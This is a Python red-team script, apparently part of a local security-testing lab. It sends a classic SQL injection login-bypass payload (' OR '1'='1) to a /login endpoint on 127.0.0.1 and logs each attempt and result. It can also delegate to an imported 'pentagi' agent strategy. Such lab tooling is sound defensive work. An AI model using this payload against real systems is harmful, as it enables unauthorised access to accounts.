import json
import os
import uuid
from datetime import datetime, timezone
from pathlib import Path

import requests

try:
    from .pentagi_agent import run_pentagi_sqli_strategy
except ImportError:
    from pentagi_agent import run_pentagi_sqli_strategy

DEFAULT_RED_LOG = Path(__file__).resolve().parent.parent / "logs" / "red.jsonl"
SCHEMA_VERSION = "1.0.0"


def iso_now() -> str:
    return datetime.now(timezone.utc).isoformat()


def resolve_red_log_path() -> Path:
    return Path(os.getenv("RED_LOG", str(DEFAULT_RED_LOG)))


def resolve_red_session_id() -> str:
    run_id = str(os.getenv("RUN_ID") or "manual").strip() or "manual"
    return str(os.getenv("RED_SESSION_ID") or f"red-sqli-{run_id}").strip()


def append_jsonl(path: Path, payload: dict):
    path.parent.mkdir(parents=True, exist_ok=True)
    with path.open("a", encoding="utf-8") as handle:
        handle.write(json.dumps(payload, ensure_ascii=False) + "\n")


def log_red_event(event: str, **fields):
    payload = {
        "schema_version": SCHEMA_VERSION,
        "event": event,
        "ts": iso_now(),
        "run_id": os.getenv("RUN_ID"),
    }
    payload.update(fields)
    append_jsonl(resolve_red_log_path(), payload)


def attack_sql_injection(base_url: str | None = None) -> dict:
    base_url = (base_url or os.getenv("BASE_URL", "http://127.0.0.1:5000")).rstrip("/")
    url = f"{base_url}/login"
    request_id = uuid.uuid4().hex
    payload = {
        "username": "admin",
        "password": "' OR '1'='1",
    }
    session_id = resolve_red_session_id()

    log_red_event(
        "RED_ATTACK_ATTEMPT",
        request_id=request_id,
        ip="127.0.0.1",
        username=payload["username"],
        target=url,
        attack="SQLI_LOGIN_BYPASS",
        payload_signature="classic_or_true",
        result="ATTEMPT",
    )

    try:
        response = requests.post(
            url,
            data=payload,
            headers={"X-Request-ID": request_id, "X-Session-Id": session_id},
            timeout=5,
        )
    except requests.RequestException as exc:
        result = {
            "request_id": request_id,
            "status_code": None,
            "response": "",
            "error": str(exc),
            "result": "ERROR",
            "attack_blocked": None,
        }
        log_red_event("RED_ATTACK_RESULT", **result)
        return result

    result = {
        "request_id": request_id,
        "status_code": response.status_code,
        "response": response.text,
        "error": "",
        "result": "BLOCKED" if response.status_code == 401 else "POTENTIALLY_SUCCESSFUL",
        "attack_blocked": response.status_code == 401,
    }
    log_red_event("RED_ATTACK_RESULT", **result)
    return result


def resolve_red_provider() -> str:
    return (os.getenv("RED_PROVIDER", "pentagi") or "pentagi").strip().lower()


def run_selected_attack(base_url: str | None = None, provider: str | None = None) -> dict:
    selected = (provider or resolve_red_provider()).strip().lower()
    base = (base_url or os.getenv("BASE_URL", "http://127.0.0.1:5000")).rstrip("/")

    if selected in {"legacy", "default", "sqli"}:
        log_red_event("RED_PROVIDER_SELECTED", provider="legacy")
        return attack_sql_injection(base_url=base)

    if selected == "pentagi":
        log_red_event("RED_PROVIDER_SELECTED", provider="pentagi")
        return run_pentagi_sqli_strategy(base_url=base, log_red_event=log_red_event)

    log_red_event(
        "RED_PROVIDER_UNSUPPORTED",
        provider_requested=selected,
        fallback_provider="pentagi",
    )
    log_red_event("RED_PROVIDER_SELECTED", provider="pentagi")
    return run_pentagi_sqli_strategy(base_url=base, log_red_event=log_red_event)


if __name__ == "__main__":
    attack_result = run_selected_attack()
    print(json.dumps(attack_result, ensure_ascii=False))

    if attack_result.get("status_code") is None:
        raise SystemExit(1)
